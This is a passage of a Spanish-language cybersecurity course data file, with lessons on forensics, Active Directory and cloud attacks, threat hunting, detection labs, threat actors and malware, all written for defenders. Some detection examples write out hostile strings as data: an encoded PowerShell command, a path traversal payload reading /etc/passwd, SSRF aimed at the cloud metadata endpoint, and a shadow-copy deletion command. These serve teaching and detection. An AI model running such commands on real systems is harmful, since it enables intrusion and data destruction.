          'Toma una imagen de memoria antes de apagar un sistema: la RAM contiene procesos en ejecución, conexiones de red, claves de cifrado y malware sin archivos que desaparecen al cortar la energía. Captúrala con herramientas como WinPmem (Windows) o LiME (Linux) y analízala con Volatility.',
          'Una imagen forense es una copia bit a bit de todo el disco, incluidos los archivos borrados y el espacio no asignado, a diferencia de una copia de archivos común. Calcula el hash del origen y de la imagen antes y después de la adquisición para probar la integridad, y usa un bloqueador de escritura para evitar cualquier cambio en el medio de evidencia.',
          'Una retención legal (legal hold) ordena a la organización preservar los datos relevantes frente al borrado, anulando los calendarios normales de retención.',
        ],
      },
      {
        heading: 'Análisis',
        body: [
          'El análisis de línea de tiempo ordena los artefactos por hora para reconstruir lo que hizo el atacante; herramientas como Plaso construyen «superlíneas de tiempo» a partir de docenas de fuentes a la vez.',
          'En Windows, los archivos Prefetch, junto con Amcache y ShimCache, muestran qué programas se ejecutaron y cuándo, incluso después de que el atacante borró el ejecutable.',
        ],
      },
      {
        heading: 'Dirigir la respuesta',
        body: [
          'La contención detiene la propagación (aislar equipos, deshabilitar cuentas, bloquear el C2); la erradicación elimina la causa (malware, persistencia, la vulnerabilidad explotada). Luego recupera y monitorea de cerca por si hay reinfección.',
          'Durante un incidente mayor, comunícate fuera de banda: el atacante puede estar leyendo el correo y el chat normales. Usa un canal separado acordado de antemano. Un manual de respuesta (playbook) es un procedimiento predefinido, paso a paso, para un tipo de incidente, como phishing, ransomware o una cuenta comprometida, para que nadie improvise bajo presión.',
          'La dirección decide, con asesoría legal, si notificar y cuándo a los reguladores y a los clientes, siguiendo las leyes y contratos aplicables. Los plazos varían: el GDPR exige 72 horas ante el regulador, y las empresas públicas de EE. UU. deben revelar los incidentes materiales a la SEC dentro de los cuatro días hábiles siguientes a determinar la materialidad.',
          'Termina con una revisión de lecciones aprendidas sin culpas, y luego actualiza los manuales de respuesta y las detecciones.',
        ],
      },
    ],
    examples: [
      {
        title: 'Orden de volatilidad en la práctica',
        code: '1. Registros de CPU, caché      (se pierden en nanosegundos; rara vez se capturan)\n2. Memoria, conexiones de red   (winpmem / netstat -ano)\n3. Procesos en ejecución        (árbol de procesos del EDR)\n4. Disco                        (imagen forense mediante bloqueador de escritura)\n5. Registros remotos            (SIEM, cortafuegos)\n6. Copias de seguridad y archivos',
        explanation: 'Recoge primero la evidencia más volátil. Desconectar la energía antes de capturar la memoria destruye el malware en ejecución, las claves y el estado de la red.',
      },
    ],
    cheatSheet: [
      ['Imagen de memoria primero', 'RAM: procesos, conexiones, claves, malware sin archivos'],
      ['WinPmem / LiME / Volatility', 'Capturar RAM de Windows / Linux / analizar'],
      ['Imagen forense', 'Bit a bit, incluido el espacio borrado; calcular su hash'],
      ['Bloqueador de escritura', 'Sin cambios en el medio de evidencia'],
      ['Retención legal', 'Preservar datos; anula la retención'],
      ['Línea de tiempo (Plaso)', 'Reconstruir acciones por hora'],
      ['Prefetch / Amcache / ShimCache', 'Qué se ejecutó en Windows, y cuándo'],
      ['Contención vs. erradicación', 'Detener la propagación vs. eliminar la causa'],
      ['Comunicación fuera de banda', 'El atacante puede leer el correo y el chat'],
      ['Notificación', 'Dirección + legal; GDPR 72 h, SEC 4 días hábiles'],
      ['Lecciones aprendidas', 'Sin culpas; actualizar manuales y detecciones'],
    ],
    further_reading: [
      { title: 'NIST SP 800-61 Rev. 2: Computer Security Incident Handling Guide', url: 'https://csrc.nist.gov/pubs/sp/800/61/r2/final' },
      { title: 'NIST SP 800-86: Guide to Integrating Forensic Techniques into Incident Response', url: 'https://csrc.nist.gov/pubs/sp/800/86/final' },
      { title: 'Volatility Foundation — análisis forense de memoria', url: 'https://www.volatilityfoundation.org/' },
    ],
  },

  'cy-ad-cloud-attacks': {
    overview: [
      'Active Directory y los proveedores de identidad en la nube son donde una cuenta comprometida puede convertirse en el control de todo. Los atacantes rara vez necesitan exploits exóticos: siguen rutas de permisos y roban tokens.',
      'Esta lección cubre las rutas de ataque de BloodHound, los Golden Tickets y DCSync, LAPS y el modelo de administración por niveles, la fatiga por MFA y el phishing de adversario en el medio (adversary-in-the-middle), y los ataques a la identidad en la nube, desde claves filtradas hasta el robo de tokens.',
    ],
    learn: [
      {
        heading: 'Rutas de ataque en Active Directory',
        body: [
          'BloodHound mapea las relaciones de Active Directory (membresías de grupos, sesiones, ACL) para mostrar rutas de ataque desde cualquier cuenta hasta las privilegiadas. Los defensores también lo usan, para encontrar y eliminar primero las rutas más riesgosas.',
          'Un Golden Ticket es un ticket de concesión de tickets Kerberos falsificado, hecho con el hash de la cuenta KRBTGT, que otorga acceso a todo el dominio. Remédialo restableciendo la contraseña de KRBTGT dos veces, porque la contraseña anterior sigue siendo válida. DCSync se hace pasar por un controlador de dominio para solicitar hash de contraseñas mediante replicación; necesita derechos de replicación, así que monitorea el ID de evento 4662 en busca de los GUID de replicación desde cuentas que no sean controladores de dominio.',
        ],
      },
      {
        heading: 'Endurecer AD',
        body: [
          'Las contraseñas de administrador local compartidas permiten que una máquina comprometida las desbloquee todas. Windows LAPS da a cada dispositivo una contraseña de administrador local única y rotativa.',
          'El modelo de administración por niveles separa las cuentas de administrador para controladores de dominio, servidores y estaciones de trabajo, de modo que las credenciales robadas de una computadora portátil nunca puedan exponer a un administrador de dominio.',
        ],
      },
      {
        heading: 'Vencer a MFA',
        body: [
          'La fatiga por MFA (bombardeo de notificaciones push) inunda de avisos push hasta que un usuario cansado aprueba uno; la coincidencia de números y la MFA resistente al phishing lo detienen. Los kits de phishing de adversario en el medio, como Evilginx, actúan como proxy de la página de inicio de sesión real y roban la cookie de sesión después de que el usuario completa MFA. FIDO2 y las llaves de acceso (passkeys) se resisten a esto porque la credencial está vinculada al dominio genuino.',
        ],
      },
      {
        heading: 'Ataques a la identidad en la nube',
        body: [
          'El acceso inicial común en la nube proviene de claves de acceso filtradas (a menudo en repositorios de código) y almacenamiento público mal configurado: escanea los repositorios en busca de secretos y bloquea los buckets públicos por defecto. Una concesión ilícita de consentimiento OAuth engaña a un usuario para que apruebe el acceso de una aplicación maliciosa a sus datos; restringe el consentimiento de los usuarios y revisa los permisos de las aplicaciones con regularidad.',
          'El plano de control de la nube (la capa de IAM y API) es crítico, porque quien lo controla controla cada recurso. Protege las cuentas raíz y de administrador global con MFA fuerte, alertas y procedimientos de emergencia (break-glass). El robo de tokens roba tokens de sesión o de actualización para actuar como el usuario sin la contraseña ni MFA; las vidas cortas de los tokens, la vinculación de tokens y el acceso condicional lo limitan.',
        ],
      },
    ],
    examples: [
      {
        title: 'Detectar Kerberoasting',
        code: 'Evento 4769 (ticket de servicio Kerberos solicitado)\n  Cuenta:         jdoe\n  Servicio:       MSSQLSvc/sql01.corp.local:1433\n  Cifrado ticket: 0x17 (RC4-HMAC)\n  ...repetido para 46 cuentas de servicio diferentes en 2 minutos',
        explanation: 'Un usuario que solicita tickets RC4 para docenas de SPN es un patrón clásico de Kerberoasting: los tickets se crackean sin conexión. Defiéndete con contraseñas gMSA largas y cifrado solo AES.',
      },
    ],
    cheatSheet: [
      ['BloodHound', 'Grafo de rutas de ataque en AD (ofensa y defensa)'],
      ['Golden Ticket', 'TGT falsificado desde el hash de KRBTGT; restablecer KRBTGT dos veces'],
      ['DCSync', 'Replicación para robar hash; vigilar 4662'],
      ['Windows LAPS', 'Contraseñas de administrador local únicas y rotativas'],
      ['Administración por niveles', 'Administradores separados de DC / servidores / estaciones'],
      ['Fatiga por MFA', 'Bombardeo push; coincidencia de números'],
      ['AiTM (Evilginx)', 'Roba la cookie de sesión; FIDO2 se resiste'],
      ['Claves filtradas / buckets públicos', 'Principal acceso inicial en la nube'],
      ['Concesión ilícita de consentimiento', 'Aplicación OAuth maliciosa; restringir el consentimiento'],
      ['Plano de control', 'La capa IAM/API controla todo'],
      ['Robo de tokens', 'Vidas cortas, vinculación, acceso condicional'],
    ],
    further_reading: [
      { title: 'Documentación de BloodHound', url: 'https://bloodhound.readthedocs.io/' },
      { title: 'HackTricks — Metodología de Active Directory', url: 'https://book.hacktricks.xyz/windows-hardening/active-directory-methodology' },
      { title: 'Descripción general del acceso condicional de Microsoft Entra', url: 'https://learn.microsoft.com/en-us/entra/identity/conditional-access/overview' },
    ],
  },
  "cy-threat-intel": {
    "cheatSheet": [
      [
        "Estratégica / operacional / táctica",
        "Líderes / campañas / TTP e IoC"
      ],
      [
        "Ciclo de vida",
        "Dirección, recopilación, procesamiento, análisis, difusión, retroalimentación"
      ],
      [
        "CISA KEV",
        "Explotadas conocidas: corregir primero"
      ],
      [
        "EPSS",
        "Probabilidad de explotación pronta"
      ],
      [
        "Atribución",
        "Quién: difícil, menos accionable que los TTP"
      ],
      [
        "TLP",
        "RED, AMBER, GREEN, CLEAR"
      ],
      [
        "Hipótesis",
        "Afirmación comprobable sobre el comportamiento atacante"
      ],
      [
        "Stack counting",
        "Valores raros en la flota"
      ],
      [
        "Resultado de la caza",
        "Una detección nueva o mejor"
      ],
      [
        "Honeytokens",
        "Credenciales señuelo: alertas de alta fidelidad"
      ]
    ],
    "examples": [
      {
        "code": "Pirámide del dolor\nValores hash        d41d8cd9...        trivial de cambiar para el atacante\nDirecciones IP      185.220.101.4      fácil\nDominios            upd-check[.]net    simple\nArtefactos          clave Run 'Updater' molesto\nHerramientas        Cobalt Strike      desafiante\nTTP                 T1003.001 LSASS    duro: obliga a una técnica nueva",
        "explanation": "Bloquear un hash le cuesta al atacante una recompilación; detectar el acceso a la memoria LSASS le cuesta su método. Prioriza la inteligencia que puedas convertir en detecciones de comportamiento.",
        "title": "Del IOC al TTP"
      }
    ],
    "further_reading": [
      {
        "title": "CISA Known Exploited Vulnerabilities Catalog",
        "url": "https://www.cisa.gov/known-exploited-vulnerabilities-catalog"
      },
      {
        "title": "FIRST — Exploit Prediction Scoring System (EPSS)",
        "url": "https://www.first.org/epss/"
      },
      {
        "title": "FIRST — Traffic Light Protocol",
        "url": "https://www.first.org/tlp/"
      }
    ],
    "learn": [
      {
        "body": [
          "La inteligencia de amenazas viene en tres niveles, desde la sala de juntas hasta la consola del SOC.",
          {
            "stack": {
              "items": [
                {
                  "badge": "S",
                  "does": "Tendencias y riesgos a largo plazo para quienes deciden.",
                  "name": "Estratégica",
                  "tag": "Líderes"
                },
                {
                  "badge": "O",
                  "does": "Campañas específicas en el medio: quién, qué y cuándo.",
                  "name": "Operacional",
                  "tag": "Planificadores"
                },
                {
                  "badge": "T",
                  "does": "TTP e IoC para detectar y bloquear.",
                  "name": "Táctica",
                  "tag": "Defensores"
                }
              ],
              "title": "Niveles de inteligencia"
            }
          },
          "El ciclo de vida de la inteligencia parte de las preguntas que tu organización necesita responder, no de los feeds que puedas comprar.",
          {
            "stack": {
              "items": [
                {
                  "badge": "1",
                  "does": "Fijar requisitos: ¿qué decisiones debe apoyar esta inteligencia?",
                  "name": "Dirección"
                },
                {
                  "badge": "2",
                  "does": "Reunir datos de feeds, registros, OSINT y socios.",
                  "name": "Recopilación"
                },
                {
                  "badge": "3",
                  "does": "Normalizar, traducir y deduplicar los datos brutos.",
                  "name": "Procesamiento"
                },
                {
                  "badge": "4",
                  "does": "Convertir datos en juicios que responden a los requisitos.",
                  "name": "Análisis"
                },
                {
                  "badge": "5",
                  "does": "Entregarla a la audiencia correcta en forma utilizable.",
                  "name": "Difusión"
                },
                {
                  "badge": "6",
                  "does": "Preguntar a los consumidores qué ayudó y refinar el ciclo siguiente.",
                  "name": "Retroalimentación"
                }
              ],
              "title": "El ciclo de vida de la inteligencia"
            }
          }
        ],
        "heading": "Niveles y ciclo de vida de la inteligencia"
      },
      {
        "body": [
          "El catálogo Known Exploited Vulnerabilities (KEV) de CISA lista vulnerabilidades confirmadas como explotadas en el mundo real; corrige esas primero (las agencias federales de EE. UU. tienen plazos obligatorios). EPSS, de FIRST, estima la probabilidad de que una vulnerabilidad se explote pronto. Combina KEV, EPSS, CVSS y el contexto de tus activos en lugar de ordenar solo por CVSS.",
          "La atribución — identificar quién está detrás de un ataque — es difícil y a menudo menos útil para un defensor que conocer los TTP, que es lo que realmente puedes detectar."
        ],
        "heading": "Priorizar qué corregir"
      },
      {
        "body": [
          "El Traffic Light Protocol etiqueta cuán ampliamente puede compartirse la inteligencia: TLP:RED (solo destinatarios nombrados), AMBER, GREEN y TLP:CLEAR (público).",
          "Una caza parte de una hipótesis comprobable sobre el comportamiento del atacante en tu entorno, como «los atacantes usan tareas programadas para persistencia en servidores». El stack counting cuenta ocurrencias de un valor en la flota para revelar valores raros: un autorun en 3 de 5.000 equipos destaca de inmediato.",
          "Una caza exitosa debería producir una detección automatizada nueva o mejorada. Las cacerías que no encuentran nada igualmente documentan la cobertura."
        ],
        "heading": "Compartición y caza"
      },
      {
        "body": [
          "La ventaja clave de la tecnología de engaño (deception) son alertas de muy alta fidelidad, porque los usuarios legítimos nunca tocan los señuelos. Los honeytokens, como credenciales falsas plantadas en memoria o archivos, atrapan a los atacantes durante el movimiento lateral."
        ],
        "heading": "Engaño"
      },
      {
        "body": [
          "Empieza con un informe real: la inteligencia dice que un afiliado de ransomware explota appliances VPN expuestos a Internet, y lista las direcciones IP y user-agents de sus escaneos. El informe solo no cambia nada: la caza es lo que lo convierte en defensa.",
          "Formula una hipótesis comprobable: «Si el afiliado nos sondeó, los registros de nuestra puerta de enlace VPN mostrarán intentos de autenticación desde esas direcciones en los últimos 30 días». Busca en los registros y verifica si algún intento tuvo éxito: un sondeo es ruido, un inicio de sesión exitoso es un incidente.",
          "Encuentres lo que encuentres, cierra el ciclo. Un hallazgo se convierte en contención, una dirección bloqueada y una nueva detección del patrón de escaneo. Ningún hallazgo igualmente produce algo: una detección que ahora vigila el patrón y una nota de que la cobertura existe. Esa es la diferencia entre recopilar inteligencia y usarla."
        ],
        "heading": "Una caza trabajada: de la inteligencia a la detección"
      }
    ],
    "overview": [
      "La inteligencia de amenazas solo es útil cuando cambia lo que hacen los defensores: qué vulnerabilidad corregir primero, qué comportamiento cazar, qué detección escribir. La caza (hunting) cierra el ciclo probando la inteligencia contra tu propio entorno.",
      "Esta lección cubre los niveles de inteligencia y su ciclo de vida, la priorización de vulnerabilidades con KEV y EPSS, la atribución, las reglas de compartición (TLP), hipótesis y técnicas de caza, y el engaño (deception)."
    ]
  },
  "cy-detection-labs": {
    "cheatSheet": [
      [
        "T1110 credential stuffing",
        "Ráfaga de 401, muchos usuarios, una fuente"
      ],
      [
        "T1595 enumeración",
        "Pico de 404, muchas rutas distintas"
      ],
      [
        "T1552.005 SSRF",
        "url= a 169.254.169.254"
      ],
      [
        "T1083 traversal",
        "Decodificar primero; vigilar %252e doble codificación"
      ],
      [
        "Volumétrica frente a slowloris",
        "RPS alto frente a concurrencia que nunca completa"
      ],
      [
        "connflood",
        "Conexiones ≈ solicitudes"
      ],
      [
        "Rapid reset",
        "CVE-2023-44487: abiertos ≫ completados"
      ],
      [
        "NTP monlist",
        "~556x, puerto UDP de origen 123"
      ],
      [
        "Reflexión memcached",
        "10.000x+, UDP 11211"
      ],
      [
        "T1036 disfraz",
        "Extensión doble o incoherente"
      ],
      [
        "T1547.001 / T1053.005",
        "Clave Run (Sysmon 12/13) / tarea (4698)"
      ],
      [
        "T1071 beacon",
        "Periodicidad, no volumen"
      ],
      [
        "events.jsonl",
        "Verdad fundamental para calificar detecciones"
      ]
    ],
    "examples": [
      {
        "code": "rule: encoded_powershell\ntest:\n  given:  process.command_line = \"powershell.exe -nop -enc SQBFAFgA\"\n  expect: alert\n  given:  process.command_line = \"powershell.exe -File backup.ps1\"\n  expect: no_alert",
        "explanation": "Cada regla viene con una muestra maliciosa y una benigna, así un cambio que rompe la detección o inunda a los analistas con falsos positivos falla en CI, no en producción.",
        "title": "Una prueba de detección como código"
      }
    ],
    "further_reading": [
      {
        "title": "DetectionLab — Chris Long",
        "url": "https://github.com/clong/DetectionLab"
      },
      {
        "title": "Atomic Red Team",
        "url": "https://github.com/redcanaryco/atomic-red-team"
      },
      {
        "title": "Splunk Attack Range",
        "url": "https://github.com/splunk/attack_range"
      }
    ],
    "learn": [
      {
        "body": [
          "El credential stuffing (T1110) se ve como una ráfaga de respuestas 401 para muchos nombres de usuario distintos desde una fuente contra `/login`. La enumeración y el directory busting (T1595) se ven como un pico de 404 en muchas rutas distintas desde una fuente, con algunos 200 que revelan contenido real; los accesos a `/.git`, `/.env` o rutas de administración merecen atención.",
          "El ejercicio SSRF apunta un parámetro `url=` a `169.254.169.254`, el endpoint de metadatos de instancia en la nube, donde SSRF puede filtrar credenciales IAM (T1552.005). Un nivel web nunca debería obtener URL arbitrarias suministradas por el usuario. Para path traversal (T1083), un valor `file=` como `..%2f..%2fetc/passwd` enseña la regla de coincidencia: decodifica una vez antes de comparar y vigila la doble codificación (`%252e`) que una sola decodificación deja como `%2e`."
        ],
        "heading": "Rastros de ataques web"
      },
      {
        "body": [
          "En la víctima, una inundación volumétrica muestra muchas solicitudes por segundo en conexiones reutilizadas; slowloris muestra la concurrencia subiendo mientras las solicitudes nunca se completan. Una inundación de conexiones abre un socket nuevo por solicitud (conexiones ≈ solicitudes), mientras una volumétrica reutiliza conexiones keep-alive (solicitudes muy superiores a las conexiones).",
          "El vector rapid-reset modela CVE-2023-44487: los flujos iniciados superan ampliamente a los completados, y las conexiones se abren y luego abortan o se reinician casi de inmediato.",
          "El lab de amplificación mide el factor de amplificación de cada protocolo sin atacar a nadie, porque nunca falsifica una IP de origen: las respuestas grandes vuelven al remitente. NTP `monlist` amplifica unas 556x, respondiendo desde el puerto UDP de origen 123; memcached sobre UDP 11211 es mucho mayor (CISA lista 10.000x a 51.000x), por eso servidores memcached expuestos estuvieron detrás de inundaciones récord."
        ],
        "heading": "DDoS y amplificación"
      },
      {
        "body": [
          "El señuelo se disfraza (T1036) con una extensión doble o incoherente: el nombre afirma `.pdf` o `.txt`, pero el tipo real es ejecutable. Correlaciona la Mark of the Web (Zone.Identifier) del archivo descargado con su ejecución posterior.",
          "La etapa de persistencia escribe una clave Run, atrapada por los Event ID 12 y 13 de Sysmon (clave y valor de registro establecidos) en `...\\CurrentVersion\\Run` o por un diff de Autoruns (T1547.001), y simula una tarea programada, atrapada por el Event ID 4698 de Security o `schtasks.exe` en la telemetría de procesos (T1053.005). Su beacon C2 (T1071) se encuentra por la periodicidad, no el volumen: pequeños check-ins repetidos a un destino en un intervalo casi constante."
        ],
        "heading": "La cadena del señuelo de tarjeta de regalo"
      },
      {
        "body": [
          "Cada lab escribe un archivo `events.jsonl`: una línea de tiempo de verdad fundamental de exactamente lo que hizo la simulación. Ejecuta un ejercicio, captúralo con Sysmon, EDR o Wireshark y luego compara tus alertas con la clave. Todo lo que esté en la clave y no hayas atrapado es tu próxima detección por escribir."
        ],
        "heading": "Califícate con la clave de respuestas"
      }
    ],
    "overview": [
      "Leer sobre detecciones solo llega hasta cierto punto. Las simulaciones CyberSecurity_Lab generan rastros reales de ataque de forma segura, para que puedas ejecutar un ejercicio, capturarlo con tus propias herramientas y verificar qué atrapaste realmente.",
      "Esta lección recorre los cuatro labs (ataques web, DDoS, amplificación y la cadena del señuelo de tarjeta de regalo), cómo se ve cada ataque en la telemetría y cómo usar la clave de respuestas de cada lab para calificar tus detecciones."
    ]
  },
  "cy-threat-actors": {
    "cheatSheet": [
      [
        "APT",
        "Con recursos, paciente, dirigida (a menudo Estado-nación)"
      ],
      [
        "Hacktivista",
        "Causa política, quiere publicidad"
      ],
      [
        "Tipos de insider",
        "Malicioso, negligente, comprometido"
      ],
      [
        "TTP",
        "Tácticas, técnicas, procedimientos"
      ],
      [
        "Whaling",
        "Spear phishing dirigido a ejecutivos"
      ],
      [
        "Vishing / smishing",
        "Phishing por voz / SMS"
      ],
      [
        "BEC",
        "Fraude de correo ejecutivo, normalmente sin malware"
      ],
      [
        "Pretexting",
        "Escenario inventado para extraer información"
      ],
      [
        "Baiting",
        "Señuelo tentador: USB, descarga falsa"
      ],
      [
        "Tailgating",
        "Seguir a alguien por una puerta segura"
      ],
      [
        "Watering hole",
        "Comprometer sitios que visita el objetivo"
      ],
      [
        "Typosquatting",
        "Dominios parecidos para phishing"
      ]
    ],
    "examples": [
      {
        "code": "Tipo de actor      Motivo          Objetivo típico       Relevancia para un hospital regional\n-----------------  --------------  --------------------  ------------------------------------\nBanda ransomware   Dinero          Quien pague           Alta\nEstado-nación      Espionaje       Investigación, gob.   Media (datos de ensayos clínicos)\nHacktivista        Ideología       Sitios públicos       Baja-media\nInsider            Dinero/rencor   Su empleador          Media",
        "explanation": "El modelado de amenazas empieza por quién probablemente vendrá por ti y por qué; eso, no los titulares, decide adónde va el presupuesto.",
        "title": "Perfilar un actor para tu organización"
      }
    ],
    "further_reading": [
      {
        "title": "MITRE ATT&CK — Groups",
        "url": "https://attack.mitre.org/groups/"
      },
      {
        "title": "The DFIR Report",
        "url": "https://thedfirreport.com/"
      },
      {
        "title": "CISA — Actores cibernéticos de Estado-nación",
        "url": "https://www.cisa.gov/topics/cyber-threats-and-advisories/nation-state-cyber-actors"
      }
    ],
    "learn": [
      {
        "body": [
          "Las amenazas persistentes avanzadas (APT), normalmente respaldadas por un Estado-nación, tienen recursos, paciencia y objetivo: permanecen meses en redes persiguiendo espionaje o sabotaje. Los atacantes oportunistas rocían ransomware y phishing ampliamente, optimizando el volumen en lugar de una víctima específica.",
          "Los hacktivistas actúan por causas políticas o sociales y quieren publicidad: las desfiguraciones y el DDoS son su firma. El crimen organizado quiere dinero y opera ransomware-as-a-service como un negocio. Los insiders vienen en tres sabores: malicioso, negligente (el usuario que hizo clic) y comprometido (cuya cuenta ahora maneja un externo). El shadow IT — aplicaciones no sancionadas con datos reales — es un riesgo adyacente al insider que vive por completo fuera de la visibilidad de seguridad.",
          "TTP significa tácticas, técnicas y procedimientos: el manual del atacante. MITRE ATT&CK cataloga los TTP para que los defensores detecten patrones de comportamiento en lugar de perseguir indicadores individuales. Perfilar qué actores atacan tu sector te dice qué TTP priorizar."
        ],
        "heading": "Quién ataca y por qué"
      },
      {
        "body": [
          "El phishing es engaño masivo por correo; el spear phishing apunta a personas específicas; el whaling apunta a altos ejecutivos con pretextos muy investigados. El vishing traslada la estafa a llamadas de voz («soporte de TI» pidiendo tu código MFA) y el smishing a mensajes de texto, a menudo falsas alertas de entrega o bancarias.",
          "El compromiso de correo empresarial (BEC) rara vez lleva malware: una cuenta ejecutiva suplantada o secuestrada ordena una transferencia o un cambio de factura solo por confianza, por eso los equipos de finanzas necesitan su propia capacitación. El pretexting inventa un escenario para extraer información, el baiting ofrece algo tentador (el USB en el estacionamiento) y el tailgating sigue a una persona autorizada por una puerta segura.",
          "Los ataques watering hole comprometen sitios web que los objetivos ya visitan en lugar de atacarlos directamente. El typosquatting registra dominios parecidos para cosechar credenciales. Las campañas de influencia coordinan desinformación mediante personas falsas. El clone phishing copia un correo real y cambia los enlaces por maliciosos, mientras el pharming envenena DNS para que incluso URL bien escritas aterricen en la copia del atacante. La defensa contra todo eso es proceso y cultura: verifica fuera de banda."
        ],
        "heading": "Vectores de ingeniería social"
      },
      {
        "body": [
          "Saber quién podría atacarte solo es útil si cambia lo que haces. Empieza con los actores realistamente interesados en tu organización y busca las técnicas que se sabe que usan; los grupos de MITRE ATT&CK y los informes de amenazas de proveedores las listan. Luego verifica si tus registros verían esas técnicas y si tus controles las detendrían. Esa lista de brechas es una hoja de ruta de seguridad mucho mejor que un top diez genérico.",
          "La capacidad y el motivo también fijan expectativas para la respuesta a incidentes. Una banda de ransomware motivada por dinero quiere un pago rápido y pasará del acceso al cifrado en días. Un grupo patrocinado por un Estado puede permanecer oculto meses, así que encontrar un implante debería iniciar una caza de otros en lugar de terminar reinstalando una máquina."
        ],
        "heading": "Convertir el conocimiento de actores en defensa"
      }
    ],
    "overview": [
      "Toda defensa empieza por saber quién podría atacar y por qué. Un banco enfrenta al crimen organizado que persigue dinero; un contratista de defensa enfrenta a Estados-nación que persiguen secretos; todos enfrentan phishing. Los actores de amenazas difieren en recursos, paciencia y objetivos, y esas diferencias dictan qué controles importan más.",
      "Esta lección cubre los principales tipos de actores (APT de Estado-nación, hacktivistas, insiders, crimen organizado), el concepto de TTP y los vectores de ingeniería social que Security+ espera que reconozcas: variantes de phishing, BEC, pretexting, watering holes y más."
    ]
  },
  "cy-malware": {
    "cheatSheet": [
      [
        "Ransomware",
        "Cifra datos, exige pago"
      ],
      [
        "Doble extorsión",
        "Cifrar + amenazar con filtrar"
      ],
      [
        "Troyano / RAT",
        "Instalador disfrazado / control remoto"
      ],
      [
        "Gusano frente a virus",
        "Se propaga solo frente a anfitrión + usuario"
      ],
      [
        "Sin archivos",
        "Solo memoria mediante herramientas legítimas"
      ],
      [
        "Rootkit / bootkit",
        "Se esconde en el SO / en el arranque"
      ],
      [
        "Bomba lógica",
        "Se activa por condición o fecha"
      ],
      [
        "Puerta trasera",
        "Acceso oculto saltando la autenticación"
      ],
      [
        "Packer",
        "Evade firmas mediante cifrado"
      ],
      [
        "Polimórfico",
        "Vuelve a cifrar cada copia"
      ],
      [
        "Process hollowing",
        "Código malicioso en memoria de proceso legítimo"
      ],
      [
        "Wiper",
        "Destruye datos, sin rescate (NotPetya)"
      ]
    ],
    "examples": [
      {
        "code": "$ sha256sum invoice.exe\n7a1c...9e3f  invoice.exe          -> buscar en VirusTotal\n$ file invoice.exe\nPE32 executable (GUI) Intel 80386  -> binario Windows pese a 'invoice'\n$ strings -n 8 invoice.exe | grep -Ei 'http|\\.onion|vssadmin'\nvssadmin delete shadows /all /quiet  -> comportamiento ransomware",
        "explanation": "Hash, tipo de archivo y cadenas toman un minuto y no necesitan ejecución. Eliminar copias de sombra es un fuerte indicador de ransomware. Ejecuta cualquier cosa más solo en un sandbox aislado.",
        "title": "Triaje estático de una muestra"
      }
    ],
    "further_reading": [
      {
        "title": "MITRE ATT&CK — Software",
        "url": "https://attack.mitre.org/software/"
      },
      {
        "title": "MalwareBazaar — abuse.ch",
        "url": "https://bazaar.abuse.ch/"
      },
      {
        "title": "NIST SP 800-83 Rev. 1: Guide to Malware Incident Prevention and Handling",
        "url": "https://csrc.nist.gov/pubs/sp/800/83/r1/final"
      }
    ],
    "learn": [
      {
        "body": [
          "El ransomware cifra datos y exige pago; las cepas modernas añaden doble extorsión, amenazando con publicar datos robados, por eso las copias de seguridad por sí solas ya no lo vencen. Un troyano se disfraza de software legítimo que el usuario instala voluntariamente, y un RAT (Remote Access Trojan) luego da al atacante control remoto total de la máquina.",
          "Los gusanos se propagan solos por las redes mientras los virus necesitan un archivo anfitrión y acción del usuario para extenderse. El malware sin archivos se ejecuta por completo en memoria mediante herramientas legítimas como PowerShell y WMI, sin dejar binario que el antivirus encuentre, pero EDR y Sysmon aún pueden verlo. Los rootkits se esconden subvirtiendo el propio sistema operativo, y los bootkits van más lejos, infectando el proceso de arranque para sobrevivir incluso a una reinstalación del SO; Secure Boot es la mitigación.",
          "Los keyloggers registran pulsaciones para robar credenciales, el spyware monitorea actividad en secreto, las bombas lógicas esperan una condición de activación (la clásica venganza del admin descontento) y las puertas traseras proporcionan acceso oculto saltando la autenticación normal. Los droppers y downloaders son malware de primera etapa cuyo único trabajo es entregar la carga real."
        ],
        "heading": "El zoológico del malware"
      },
      {
        "body": [
          "Los atacantes esconden malware con packers y crypters que comprimen o cifran el binario para vencer la detección por firmas: los ejecutables empaquetados de alta entropía son en sí una señal de alerta. El malware polimórfico vuelve a cifrar cada copia mientras el metamórfico reescribe su propio código, ambos venciendo la detección por hash. El process hollowing reemplaza la memoria de un proceso legítimo con código malicioso, y la inyección DLL obliga a procesos confiables a cargar bibliotecas hostiles.",
          "Las botnets conectan máquinas comprometidas para DDoS, spam y cryptojacking — el robo de cómputo para minar criptomonedas, delatado por picos de CPU inexplicados. Los wipers destruyen datos sin opción de recuperación (NotPetya se hizo pasar por ransomware pero era un wiper), y el ransomware-as-a-service permite a delincuentes alquilar kits de ataque a afiliados, bajando la barrera de habilidad para todos."
        ],
        "heading": "Evasión y análisis"
      },
      {
        "body": [
          "Ningún control único detiene el malware, así que las defensas cubren cada etapa. Antes de la ejecución: filtrado de correo, bloqueo de macros de Internet, listas de aplicaciones permitidas y parcheo de navegadores y lectores de documentos. Durante la ejecución: EDR que vigila comportamientos como Office lanzando PowerShell o renombrados masivos de archivos, y reglas de reducción de superficie de ataque. Después de la ejecución: filtrado de salida de red para romper el command and control, y mínimo privilegio para que un usuario comprometido no pueda alcanzar todo.",
          "La recuperación es parte de la defensa. Copias de seguridad fuera de línea o inmutables, probadas regularmente, convierten el ransomware de un evento existencial en uno costoso. Combina eso con un plan de incidentes que diga quién aísla equipos y quién decide reconstrucciones, y la organización puede responder en horas en lugar de improvisar por días."
        ],
        "heading": "Defenderse del malware en capas"
      }
    ],
    "overview": [
      "El malware no es una sola cosa: un gusano que se propaga solo, un troyano que el usuario instala voluntariamente y código sin archivos que vive solo en memoria exigen defensas completamente distintas. Security+ espera que los distingas y sepas qué implica cada uno para la detección y la respuesta.",
      "Esta lección cubre los principales tipos de malware — ransomware (incluida la doble extorsión), troyanos y RAT, gusanos frente a virus, malware sin archivos, rootkits y bootkits, spyware, bombas lógicas, puertas traseras — más las técnicas de evasión (packers, polimorfismo, process hollowing) que los hacen difíciles de atrapar."
    ]
  },
  "cy-vulns": {
    "cheatSheet": [
      [
        "Zero-day",
        "Explotado antes de que el proveedor sepa/parchee"
      ],
      [
        "Desbordamiento de búfer",
        "Escribir más allá de límites; corrección: lenguajes seguros, ASLR, DEP"
      ],
      [
        "Condición de carrera",
        "Brecha entre comprobación y uso (TOCTOU)"
      ],
      [
        "Corrección SQLi",
        "Consultas parametrizadas"
      ],
      [
        "Corrección XSS",
        "Codificación de salida + CSP"
      ],
      [
        "XSS almacenado / reflejado / DOM",
